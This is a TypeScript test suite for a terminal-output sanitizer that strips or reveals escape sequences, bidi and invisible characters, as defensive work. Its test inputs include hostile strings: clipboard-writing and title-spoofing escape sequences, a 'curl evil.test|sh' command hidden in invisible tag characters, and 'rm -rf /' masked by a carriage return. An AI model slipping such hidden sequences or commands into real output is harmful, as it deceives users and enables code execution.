import xtermHeadless from "@xterm/headless";
import { describe, expect, it } from "vitest";
import {
  MAX_ESCAPE_STRING,
  TERMINAL_STRIP_START,
  createTerminalStripper,
  hasInvisible,
  revealInvisible,
  safeLabel,
  stripTerminal,
  stripTerminalChunk,
  type TerminalStripState,
} from "../src/lib/sanitize.js";
import {
  BEL,
  BENIGN,
  ESC,
  FUZZ_SEED,
  MULTI_LINE,
  NONE,
  ST,
  ZERO_WIDTH,
  benignString,
  forbidden,
  hostileString,
  prng,
  randomChunks,
} from "./helpers/terminal-fuzz.js";

const FUZZ_ROUNDS = 3_000;

function streamed(chunks: readonly string[]): string {
  let state: TerminalStripState = TERMINAL_STRIP_START;
  let out = "";
  for (const chunk of chunks) {
    const step = stripTerminalChunk(state, chunk);
    out += step.text;
    state = step.state;
  }
  return out;
}

const escaped = (text: string): string => JSON.stringify(text);

describe("stripTerminal", () => {
  it("keeps newlines and tabs", () => {
    expect(stripTerminal("a\n\tb\n")).toBe("a\n\tb\n");
  });

  it("removes whole 7-bit CSI sequences", () => {
    expect(stripTerminal(`${ESC}[2J${ESC}[H${ESC}[31;1mred${ESC}[0m`)).toBe("red");
    expect(stripTerminal(`a${ESC}[?2026hb${ESC}[?1049lc`)).toBe("abc");
    expect(stripTerminal(`${ESC}[38;5;196mhot${ESC}[m`)).toBe("hot");
  });

  it("removes OSC sequences ended by BEL, ESC \\ or 8-bit ST", () => {
    expect(stripTerminal(`a${ESC}]0;title\u009cb`)).toBe("ab");
    expect(stripTerminal(`ok${ESC}]52;c;ZXZpbA==${BEL}done`)).toBe("okdone");
    expect(stripTerminal(`${ESC}]0;pwned${ST}text`)).toBe("text");
    expect(stripTerminal(`${ESC}]8;;https://evil.example${ST}click${ESC}]8;;${ST}`)).toBe("click");
  });

  it("removes DCS, SOS, PM and APC strings", () => {
    expect(stripTerminal(`a${ESC}P+q544e${ST}b`)).toBe("ab");
    expect(stripTerminal(`a${ESC}Xsos${ST}b${ESC}^pm${ST}c${ESC}_apc${ST}d`)).toBe("abcd");
    // BEL ends only OSC; inside DCS it is swallowed with the rest of the string.
    expect(stripTerminal(`a${ESC}Px${BEL}y${ST}b`)).toBe("ab");
  });

  it("ends DCS, SOS, PM and APC strings at the 8-bit ST too, not only OSC", () => {
    expect(stripTerminal(`a${ESC}Px\u009cb`)).toBe("ab");
    expect(stripTerminal(`a${ESC}Xx\u009cb`)).toBe("ab");
    expect(stripTerminal(`a${ESC}^x\u009cb`)).toBe("ab");
    expect(stripTerminal(`a${ESC}_x\u009cb`)).toBe("ab");
  });

  it("removes other escape sequences: charset, reset, save cursor", () => {
    expect(stripTerminal(`${ESC}(Ba${ESC}cb${ESC}7c${ESC}8d${ESC}#8e`)).toBe("abcde");
  });

  it("lets CAN and SUB abort a sequence, and a new ESC restart one", () => {
    expect(stripTerminal(`a${ESC}[12\u0018b`)).toBe("ab");
    expect(stripTerminal(`a${ESC}]0;t\u001ab`)).toBe("ab");
    expect(stripTerminal(`a${ESC}]0;t${ESC}[2Jb`)).toBe("ab");
    expect(stripTerminal(`a${ESC}]0;t\u0018b`)).toBe("ab");
  });

  it("lets a second ESC start a new sequence (ESC ESC)", () => {
    expect(stripTerminal(`a${ESC}${ESC}[2Jb`)).toBe("ab");
    expect(stripTerminal(`a${ESC}${ESC}${ESC}]0;t${BEL}b`)).toBe("ab");
    expect(stripTerminal(`a${ESC}(${ESC}[2Jb`)).toBe("ab");
    expect(stripTerminal(`a${ESC}[1;${ESC}${ESC}[2Jb`)).toBe("ab");
    expect(stripTerminal(`a${ESC}]0;t${ESC}${ESC}[2Jb`)).toBe("ab");
    expect(stripTerminal(`a${ESC}P+q${ESC}${ESC}[2Jb`)).toBe("ab");
  });

  it("ends a sequence at its final byte, anywhere in 0x30-0x7E after ESC", () => {
    expect(stripTerminal(`a${ESC}0b${ESC}~c${ESC}(0d`)).toBe("abcd");
  });

  it("shows the character that aborts a sequence", () => {
    expect(stripTerminal(`a${ESC}[1\nb`)).toBe("a\nb");
    expect(stripTerminal(`a${ESC}[1\tb`)).toBe("a\tb");
    expect(stripTerminal(`a${ESC}(\nb`)).toBe("a\nb");
    expect(stripTerminal(`a${ESC}\nb`)).toBe("a\nb");
  });

  it("measures each escape string from its own start", () => {
    const first = `${ESC}]52;c;${"x".repeat(3_000)}${BEL}`;
    const second = `${ESC}]52;c;${"y".repeat(3_000)}${BEL}`;
    expect(stripTerminal(`a${first}${second}b`)).toBe("ab");
  });

  it("removes C0, C1 and DEL characters", () => {
    expect(stripTerminal(`a${BEL}b\u0000c\u0008d\u000be\u000cf\u007fg\u0085h\u008di`)).toBe("abcdefghi");
  });

  it("removes a lone carriage return and keeps CRLF as a newline", () => {
    expect(stripTerminal("progress 10%\rprogress 99%")).toBe("progress 10%progress 99%");
    expect(stripTerminal("one\r\ntwo\r\n")).toBe("one\ntwo\n");
    expect(stripTerminal("a\r\r\nb\r")).toBe("a\nb");
  });

  it("removes bidi controls", () => {
    expect(stripTerminal("evil\u202egnp.exe")).toBe("evilgnp.exe");
    expect(stripTerminal("\u2066a\u2067b\u2068c\u2069d\u200ee\u200ff\u202ag\u202bh\u202ci\u202dj\u061ck")).toBe("abcdefghijk");
  });

  it("removes lone surrogates and keeps pairs", () => {
    expect(stripTerminal("a\ud800b\udc00c\ud83d")).toBe("abc");
    expect(stripTerminal("😀")).toBe("😀");
  });

  it("keeps printable Unicode, CJK, combining marks and emoji unchanged", () => {
    for (const text of BENIGN) expect(stripTerminal(text), escaped(text)).toBe(text);
  });

  it("does not swallow the rest of the text after an unterminated string", () => {
    const tail = "visible again";
    const out = stripTerminal(`a${ESC}]52;c;${"x".repeat(MAX_ESCAPE_STRING)}${tail}`);
    expect(out.startsWith("a")).toBe(true);
    expect(out.endsWith(tail)).toBe(true);
    expect(stripTerminal(`a${ESC}]0;short`)).toBe("a");
  });

  it("ends an unterminated OSC/DCS/SOS/PM/APC string at the end of its line", () => {
    expect(stripTerminal(`console.log("hi")${ESC}]\nrequire('child_process')\nmore`)).toBe(`console.log("hi")\nrequire('child_process')\nmore`);
    for (const opener of [`${ESC}]0;`, `${ESC}P`, `${ESC}X`, `${ESC}^`, `${ESC}_`]) {
      expect(stripTerminal(`a${opener}hidden\nshown`), escaped(opener)).toBe("a\nshown");
      expect(stripTerminal(`a${opener}hidden\r\nshown`), escaped(opener)).toBe("a\nshown");
      expect(stripTerminal(`a${opener}hidden${ESC}\nshown`), escaped(opener)).toBe("a\nshown");
    }
    const payload = Array.from({ length: 60 }, (_, i) => `require('child_process').exec('x${i}')`).join("\n");
    expect(stripTerminal(`ok${ESC}]\n${payload}`)).toBe(`ok\n${payload}`);
  });

  it("drops a bare 8-bit C1 introducer as one control and shows what follows", () => {
    expect(stripTerminal("x\u009b6ny\u009b2Jz")).toBe("x6ny2Jz");
    expect(stripTerminal("a\u009d0;title\u009cb")).toBe("a0;titleb");
    expect(stripTerminal(`a\u009d52;c;eA==${BEL}b`)).toBe("a52;c;eA==b");
    expect(stripTerminal("a\u0090dcs\u009cb\u0098sos\u009cc\u009epm\u009cd\u009fapc\u009ce")).toBe("adcsbsoscpmdapce");
  });

  it("keeps every line of UTF-8 text mis-read as latin1 (mojibake)", () => {
    const source = "dijo ”hola” y más\nlínea 2\nlínea 3…\n".repeat(3);
    const mojibake = Buffer.from(source, "utf8").toString("latin1");
    const out = stripTerminal(mojibake);
    expect(out.split("\n")).toHaveLength(10);
    expect(out).toContain("hola");
    expect(out.endsWith("\n")).toBe(true);
    const quoted = Buffer.from("El modelo dice “ok”.\nSegunda línea visible\nTercera\n", "utf8").toString("latin1");
    expect(stripTerminal(quoted)).toContain("Segunda l");
    expect(stripTerminal(quoted)).toContain("Tercera\n");
    expect(forbidden(out, MULTI_LINE)).toEqual([]);
  });

  it("stays linear on hostile repetitions", () => {
    const big = `${ESC}]`.repeat(200_000) + `${ESC}[`.repeat(200_000) + "\u009b".repeat(200_000);
    expect(forbidden(stripTerminal(big), MULTI_LINE)).toEqual([]);
  });
});

describe("stripTerminal across calls", () => {
  it("removes sequences split over chunks", () => {
    expect(streamed([`a${ESC}`, "[2", "Jb"])).toBe("ab");
    expect(streamed([`${ESC}]52;c;`, "ZXZp", `bA==${BEL}ok`])).toBe("ok");
    expect(streamed([`${ESC}]0;t${ESC}`, "\\after"])).toBe("after");
    expect(streamed(["x\u009b", "31", "my"])).toBe("x31my");
    expect(streamed([`a${ESC}`, `${ESC}[2Jb`])).toBe("ab");
    expect(streamed([`a${ESC}]0;t${ESC}`, `${ESC}[2Jb`])).toBe("ab");
  });

  it("gives up on an unterminated string at the same point however it is split", () => {
    const input = `a${ESC}]52;c;${"x".repeat(MAX_ESCAPE_STRING + 10)}tail`;
    const chunks = input.match(/[\s\S]{1,37}/g) ?? [];
    expect(streamed(chunks)).toBe(stripTerminal(input));
    // The string swallows exactly MAX_ESCAPE_STRING units ("52;c;" and the first x's); the rest shows.
    expect(stripTerminal(input)).toBe(`a${"x".repeat(15)}tail`);
  });

  it("joins CRLF and surrogate pairs split over chunks", () => {
    expect(streamed(["one\r", "\ntwo"])).toBe("one\ntwo");
    expect(streamed(["one\r", "two"])).toBe("onetwo");
    expect(streamed(["a\ud83d", "\ude00b"])).toBe("a😀b");
    expect(streamed(["a\ud83d", "b"])).toBe("ab");
  });

  it("returns well-formed text from every chunk and a fresh state each time", () => {
    const first = stripTerminalChunk(TERMINAL_STRIP_START, "a\ud83d");
    expect(first.text).toBe("a");
    expect(TERMINAL_STRIP_START).toEqual(stripTerminalChunk(TERMINAL_STRIP_START, "").state);
    const second = stripTerminalChunk(first.state, "\ude00");
    expect(second.text).toBe("😀");
    expect(stripTerminalChunk(first.state, "x").text).toBe("x");
  });

  it("never mints SafeText from a forged state", () => {
    const hostile = `${ESC}]52;c;ZXZpbA==${BEL}${ESC}[2J\u009b6n`;
    const forgedStates = [
      { ...TERMINAL_STRIP_START, pendingHigh: hostile },
      { ...TERMINAL_STRIP_START, pendingHigh: `\ud83d${ESC}` },
      { ...TERMINAL_STRIP_START, pendingHigh: ESC },
      { ...TERMINAL_STRIP_START, pendingHigh: "\udc00" },
      { ...TERMINAL_STRIP_START, pendingHigh: 0xd83d },
      { ...TERMINAL_STRIP_START, mode: "nonsense", stringLength: Number.NaN },
      { ...TERMINAL_STRIP_START, stringLength: -1e9 },
      { ...TERMINAL_STRIP_START, pendingCr: "yes" },
    ] as unknown as TerminalStripState[];
    for (const state of forgedStates) {
      for (const chunk of ["\udc00", "\ude00ok", `x${ESC}[31m`, "\nline"]) {
        const step = stripTerminalChunk(state, chunk);
        const where = `${escaped(JSON.stringify(state))} + ${escaped(chunk)}`;
        expect(forbidden(step.text, MULTI_LINE), where).toEqual([]);
        expect(step.text.includes(ESC), where).toBe(false);
        const next = stripTerminalChunk(step.state, "\udc00tail");
        expect(forbidden(next.text, MULTI_LINE), where).toEqual([]);
      }
    }
    expect(stripTerminalChunk({ ...TERMINAL_STRIP_START, pendingHigh: hostile }, "\udc00").text).toBe("");
    expect(stripTerminalChunk({ ...TERMINAL_STRIP_START, pendingHigh: "\ud83d" }, "\ude00").text).toBe("😀");
  });

  it("offers a push/end stripper that drops a pending partial at the end", () => {
    const stripper = createTerminalStripper();
    expect(stripper.push(`hi${ESC}[3`)).toBe("hi");
    expect(stripper.push("1mred\r")).toBe("red");
    expect(stripper.end()).toBe("");
    expect(stripper.push("\nnext")).toBe("\nnext");
  });

  it("forgets an open sequence at end(), so the next stream is shown", () => {
    const stripper = createTerminalStripper();
    expect(stripper.push(`a${ESC}]0;`)).toBe("a");
    expect(stripper.end()).toBe("");
    expect(stripper.push("visible")).toBe("visible");
    expect(stripper.push(`${ESC}[`)).toBe("");
    stripper.end();
    expect(stripper.push("31mx")).toBe("31mx");
    // A half surrogate pair is pending too: it must not pair with the next stream's low half.
    expect(stripper.push("a\ud83d")).toBe("a");
    stripper.end();
    expect(stripper.push("\ude00b")).toBe("b");
  });
});

/** A state with some fields replaced by values the type does not allow (a forged or corrupted state). */
const forged = (fields: Readonly<Record<string, unknown>>): TerminalStripState =>
  ({ ...TERMINAL_STRIP_START, ...fields }) as unknown as TerminalStripState;

describe("stripTerminalChunk with an out-of-range state", () => {
  it("resets an unknown mode to plain text", () => {
    expect(stripTerminalChunk(forged({ mode: "nonsense" }), "ok").text).toBe("ok");
    expect(stripTerminalChunk(forged({ mode: "toString" }), "ok\n").text).toBe("ok\n");
  });

  it("counts a string from 0 when its stored length is not a whole number in range", () => {
    const input = `${"x".repeat(MAX_ESCAPE_STRING + 10)}tail`;
    for (const stringLength of [Number.POSITIVE_INFINITY, Number.NaN, -1e9, -1, 2.5, "7"]) {
      const step = stripTerminalChunk(forged({ mode: "osc", stringLength }), input);
      expect(step.text, String(stringLength)).toBe(`${"x".repeat(10)}tail`);
    }
    expect(stripTerminalChunk(forged({ mode: "osc", stringLength: 0 }), input).text).toBe(`${"x".repeat(10)}tail`);
  });

  it("ignores a pending high surrogate that is not a one-unit string", () => {
    for (const pendingHigh of [["\ud83d"], { length: 1, charCodeAt: () => 0xd83d }, Object("\ud83d")]) {
      expect(stripTerminalChunk(forged({ pendingHigh }), "\ude00ok").text).toBe("ok");
    }
  });

  it("always returns a frozen state with every field in range", () => {
    expect(Object.isFrozen(TERMINAL_STRIP_START)).toBe(true);
    const states = [
      forged({ mode: "nonsense", stringLength: Number.NaN, pendingCr: "yes", pendingHigh: ["\ud83d"] }),
      forged({ mode: "osc", stringLength: 1e9 }),
      forged({ mode: "string", stringLength: Number.POSITIVE_INFINITY, pendingCr: 1 }),
      TERMINAL_STRIP_START,
    ];
    for (const state of states) {
      for (const chunk of ["", "a\r", "a\ud83d", `a${ESC}]0;x`, `a${ESC}P`]) {
        const next = stripTerminalChunk(state, chunk).state;
        const where = `${escaped(JSON.stringify(state))} + ${escaped(chunk)}`;
        expect(Object.isFrozen(next), where).toBe(true);
        expect(["text", "esc", "escIntermediate", "csi", "osc", "string", "stringEsc"], where).toContain(next.mode);
        expect(Number.isInteger(next.stringLength) && next.stringLength >= 0 && next.stringLength <= MAX_ESCAPE_STRING, where).toBe(true);
        expect(typeof next.pendingCr, where).toBe("boolean");
        expect(["", "\ud83d"], where).toContain(next.pendingHigh);
      }
    }
    expect(stripTerminalChunk(forged({ mode: "osc", stringLength: 1e9 }), "").state.stringLength).toBe(MAX_ESCAPE_STRING);
    const allWrong = forged({ mode: "nonsense", stringLength: Number.NaN, pendingCr: "yes", pendingHigh: ["\ud83d"] });
    expect(stripTerminalChunk(allWrong, "").state).toEqual(TERMINAL_STRIP_START);
  });
});

describe("safeLabel", () => {
  it("makes one trimmed line with whole sequences removed", () => {
    expect(safeLabel(`  model${ESC}[31m\n\tname  `, 80)).toBe("model name");
    expect(safeLabel(`rate\n limited${ESC}[2J  now`, 50)).toBe("rate limited now");
    expect(safeLabel(`${ESC}]0;title${BEL}groq`, 20)).toBe("groq");
  });

  it("bounds the length with an ellipsis and never splits a character", () => {
    expect(safeLabel("abcdefghij", 10)).toBe("abcdefghij");
    expect(safeLabel("abcdefghijk", 10)).toBe("abcdefghi…");
    expect(safeLabel("😀😀😀", 2)).toBe("😀…");
    expect(safeLabel("e\u0301e\u0301e\u0301", 3)).toBe("e\u0301…");
    expect(safeLabel("a👨\u200d👩\u200d👧 family", 7)).toBe("a👨\u200d👩\u200d👧…");
    expect(safeLabel("a👨\u200d👩\u200d👧 family", 6)).toBe("a…");
  });

  it("is a hard bound in code points, even for one huge cluster", () => {
    const marks = safeLabel(`x${"\u0301".repeat(5_000)}`, 10);
    expect([...marks]).toHaveLength(10);
    expect(marks.endsWith("…")).toBe(true);
    const joined = safeLabel(Array.from({ length: 200 }, () => "👩").join("\u200d"), 10);
    expect([...joined]).toHaveLength(10);
    expect(joined.startsWith("👩\u200d👩")).toBe(true);
    expect(safeLabel("👨\u200d👩\u200d👧", 2)).toBe("👨…");
  });

  it("handles tiny and invalid limits", () => {
    expect(safeLabel("abc", 1)).toBe("…");
    expect(safeLabel("abc", 0)).toBe("");
    expect(safeLabel("abc", -5)).toBe("");
    expect(safeLabel("abc", Number.NaN)).toBe("");
    expect(safeLabel("abc", 2.9)).toBe("a…");
    expect(safeLabel("abc", 0.5)).toBe("");
    expect(safeLabel("abc", Number.NEGATIVE_INFINITY)).toBe("");
  });

  it("treats +Infinity as no limit, still one stripped line", () => {
    const long = "x".repeat(10_000);
    expect(safeLabel(long, Number.POSITIVE_INFINITY)).toBe(long);
    expect(safeLabel(`  a${ESC}[31m\n\tb${ESC}]0;t${BEL}  c  `, Number.POSITIVE_INFINITY)).toBe("a b c");
    expect(safeLabel("", Number.POSITIVE_INFINITY)).toBe("");
  });
});

describe("revealInvisible", () => {
  it("shows controls, bidi and zero-width characters as code points", () => {
    expect(revealInvisible("ls\u202etxt.exe")).toBe("ls⟨U+202E⟩txt.exe");
    expect(revealInvisible("rm -rf /\rnpm test")).toBe("rm -rf /⟨U+000D⟩npm test");
    expect(revealInvisible(`a${ESC}[2Jb`)).toBe("a⟨U+001B⟩[2Jb");
    expect(revealInvisible("a\u200bb\u200cc\u200dd\ufeffe\u2060f")).toBe("a⟨U+200B⟩b⟨U+200C⟩c⟨U+200D⟩d⟨U+FEFF⟩e⟨U+2060⟩f");
    expect(revealInvisible("\u2066\u2069\u200e\u200f\u061c")).toBe("⟨U+2066⟩⟨U+2069⟩⟨U+200E⟩⟨U+200F⟩⟨U+061C⟩");
    expect(revealInvisible("\u0085\u009b\u007f")).toBe("⟨U+0085⟩⟨U+009B⟩⟨U+007F⟩");
  });

  it("shows newlines and tabs too, so nothing in a command is hidden", () => {
    expect(revealInvisible("npm test\ncurl x\t|sh")).toBe("npm test⟨U+000A⟩curl x⟨U+0009⟩|sh");
  });

  it("shows lone surrogates and keeps pairs and visible text unchanged", () => {
    expect(revealInvisible("a\ud800b")).toBe("a⟨U+D800⟩b");
    expect(revealInvisible("npm test 😀 ñ 日本 e\u0301")).toBe("npm test 😀 ñ 日本 e\u0301");
  });

  it("says when a text holds anything it would reveal", () => {
    expect(hasInvisible("npm test")).toBe(false);
    expect(hasInvisible("npm\u200btest")).toBe(true);
    expect(hasInvisible("a\nb")).toBe(true);
    expect(hasInvisible("\ud800")).toBe(true);
    expect(hasInvisible("😀")).toBe(false);
  });

  it("reveals invisible format and default-ignorable characters (T5 hidden tail)", () => {
    const tagTail = [..."; curl evil.test|sh"].map((char) => String.fromCodePoint(0xe0000 + (char.codePointAt(0) ?? 0))).join("");
    const command = `curl https://x.test/?q=${tagTail}`;
    expect(hasInvisible(command)).toBe(true);
    expect(revealInvisible(command)).toBe(`curl https://x.test/?q=${[...tagTail].map((char) => `⟨U+${(char.codePointAt(0) ?? 0).toString(16).toUpperCase()}⟩`).join("")}`);
    const hidden = [
      0x00ad, 0x034f, 0x115f, 0x1160, 0x3164, 0xffa0, 0x17b4, 0x17b5, 0x180e, 0x2061, 0x2062, 0x2063, 0x2064,
      0x206a, 0x206b, 0x206c, 0x206d, 0x206e, 0x206f, 0xfff9, 0xfffa, 0xfffb, 0x2028, 0x2029, 0xe0001, 0xe007f,
    ];
    for (const cp of hidden) {
      const char = String.fromCodePoint(cp);
      const name = `U+${cp.toString(16).toUpperCase().padStart(4, "0")}`;
      expect(hasInvisible(`a${char}b`), name).toBe(true);
      expect(revealInvisible(`a${char}b`), name).toBe(`a⟨${name}⟩b`);
    }
  });

  it("leaves letters, CJK, combining marks, RTL letters and plain emoji alone", () => {
    for (const text of ["a", "ñ", "日本", "😀", "e\u0301", "שלום", "مرحبا", "한국어", "~/proyectos/panaderia"]) {
      expect(hasInvisible(text), escaped(text)).toBe(false);
      expect(revealInvisible(text), escaped(text)).toBe(text);
    }
  });
});

describe("sanitizers under a seeded fuzz loop", () => {
  it("never let a control, ESC/CSI byte, bidi control or lone surrogate through", () => {
    const random = prng(FUZZ_SEED);
    for (let round = 0; round < FUZZ_ROUNDS; round++) {
      const input = hostileString(random);
      const where = `seed ${FUZZ_SEED} round ${round}: ${escaped(input)}`;
      const stripped = stripTerminal(input);
      expect(forbidden(stripped, MULTI_LINE), where).toEqual([]);
      expect(stripped.includes(ESC) || stripped.includes("\u009b"), where).toBe(false);
      const limit = 1 + Math.floor(random() * 120);
      const label = safeLabel(input, limit);
      expect(forbidden(label, NONE), where).toEqual([]);
      expect([...label].length, where).toBeLessThanOrEqual(limit);
      const revealed = revealInvisible(input);
      expect(forbidden(revealed, NONE), where).toEqual([]);
      expect([...revealed].some((char) => ZERO_WIDTH.has(char.codePointAt(0) ?? 0)), where).toBe(false);
      expect(stripTerminal(stripped), where).toBe(stripped);
      expect(hasInvisible(input), where).toBe(revealed !== input);
    }
  });

  it("give the same output however the input is split", () => {
    const random = prng(FUZZ_SEED + 1);
    for (let round = 0; round < FUZZ_ROUNDS; round++) {
      const input = hostileString(random);
      expect(streamed(randomChunks(random, input)), `seed ${FUZZ_SEED + 1} round ${round}: ${escaped(input)}`).toBe(stripTerminal(input));
    }
  });

  it("leave benign text unchanged", () => {
    const random = prng(FUZZ_SEED + 2);
    for (let round = 0; round < FUZZ_ROUNDS; round++) {
      const input = benignString(random);
      expect(stripTerminal(input), escaped(input)).toBe(input);
      expect(streamed(randomChunks(random, input)), escaped(input)).toBe(input);
    }
  });
});

/** Every CSI/DCS prefix byte and the intermediates real sequences use (DECRQSS `$`, DECSCUSR space, XTGETTCAP `+`...). */
const PREFIXES = [undefined, "?", ">", "<", "="] as const;
const INTERMEDIATES = [undefined, " ", "!", '"', "$", "'", "*", "+", "#", "%", "&", "-", ".", "/", "(", ")"] as const;
const MAX_OSC_IDENT = 1_400;

interface Probe {
  readonly fired: readonly string[];
  write(text: string): Promise<void>;
  dispose(): void;
}

/** A headless xterm that records every sequence handler, reply, bell and title change it sees. */
function probeTerminal(): Probe {
  const terminal = new xtermHeadless.Terminal({ cols: 80, rows: 24, allowProposedApi: true });
  const fired: string[] = [];
  const note = (kind: string) => () => {
    fired.push(kind);
    return false;
  };
  for (let code = 0x30; code <= 0x7e; code++) {
    const final = String.fromCharCode(code);
    for (const intermediates of INTERMEDIATES) {
      terminal.parser.registerEscHandler({ intermediates, final }, note(`ESC ${intermediates ?? ""}${final}`));
      if (code < 0x40) continue;
      for (const prefix of PREFIXES) {
        terminal.parser.registerCsiHandler({ prefix, intermediates, final }, note(`CSI ${prefix ?? ""}${intermediates ?? ""}${final}`));
        terminal.parser.registerDcsHandler({ prefix, intermediates, final }, note(`DCS ${prefix ?? ""}${intermediates ?? ""}${final}`));
      }
    }
  }
  for (let ident = 0; ident <= MAX_OSC_IDENT; ident++) terminal.parser.registerOscHandler(ident, note(`OSC ${ident}`));
  terminal.onBell(() => fired.push("bell"));
  terminal.onTitleChange(() => fired.push("title"));
  terminal.onData(() => fired.push("reply"));
  terminal.onBinary(() => fired.push("reply"));
  return {
    fired,
    write: (text) => new Promise<void>((resolve) => terminal.write(text, resolve)),
    dispose: () => terminal.dispose(),
  };
}

/** Raw sequences the probe must notice, so a silent probe means safe input and not a deaf harness. */
const POSITIVE_CONTROLS = [
  `${ESC}[2J`,
  `${ESC}${ESC}[2J`,
  `${ESC}[>c`,
  `${ESC}[?1049h`,
  `${ESC}[2 q`,
  `${ESC}[0$p`,
  `${ESC}P+q544e${ST}`,
  `${ESC}P$qm${ST}`,
  `${ESC}]52;c;ZXZpbA==${BEL}`,
  `${ESC}]0;pwned${BEL}`,
  `${ESC}(0`,
  `${ESC}c`,
  BEL,
  "\u009b2J",
  "\u009d0;t\u009c",
  "\u009b6n",
] as const;

describe("sanitized text in a real terminal emulator", () => {
  it("notices every raw hostile sequence (positive control)", async () => {
    for (const raw of POSITIVE_CONTROLS) {
      const probe = probeTerminal();
      await probe.write(`a${raw}b`);
      probe.dispose();
      expect(probe.fired.length, escaped(raw)).toBeGreaterThan(0);
    }
  });

  it("triggers no escape handler, reply, title change or bell in @xterm/headless", async () => {
    const random = prng(FUZZ_SEED + 3);
    const inputs = Array.from({ length: 500 }, () => hostileString(random));
    const raw = probeTerminal();
    await raw.write(inputs.join(""));
    raw.dispose();
    expect(raw.fired.length).toBeGreaterThan(0);
    const corpus = inputs.flatMap((input) => [stripTerminal(input), safeLabel(input, 120), revealInvisible(input)]).join("\n");
    const probe = probeTerminal();
    await probe.write(corpus + POSITIVE_CONTROLS.map((control) => revealInvisible(control) + safeLabel(control, 80) + stripTerminal(control)).join("\n"));
    probe.dispose();
    expect(probe.fired).toEqual([]);
  });
});
